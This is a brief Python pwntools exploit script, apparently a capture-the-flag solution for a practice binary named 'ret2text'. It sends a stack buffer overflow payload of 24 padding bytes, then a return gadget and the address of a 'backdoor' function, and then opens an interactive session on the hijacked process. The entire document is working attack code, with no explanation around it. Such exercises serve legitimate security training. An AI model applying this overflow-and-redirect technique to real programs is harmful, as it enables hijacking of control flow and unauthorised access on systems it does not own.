#!/usr/bin/env python3
from pwn import *

context (os='linux',arch='amd64',log_level='debug')
context.terminal = ['gnome-terminal', '--', 'sh', '-c']
p = process('./ret2text')
elf=ELF("./ret2text")
def debug(x=''):
    gdb.attach(p,x)
    pause()
p.sendlineafter(b"length of your name:", b"100")
ret_addr = 0x400561          
backdoor_addr = 0x4006e6     
payload = b'A'*24 + p64(ret_addr) + p64(backdoor_addr)
p.sendlineafter(b"What's u name?", payload)
p.interactive()
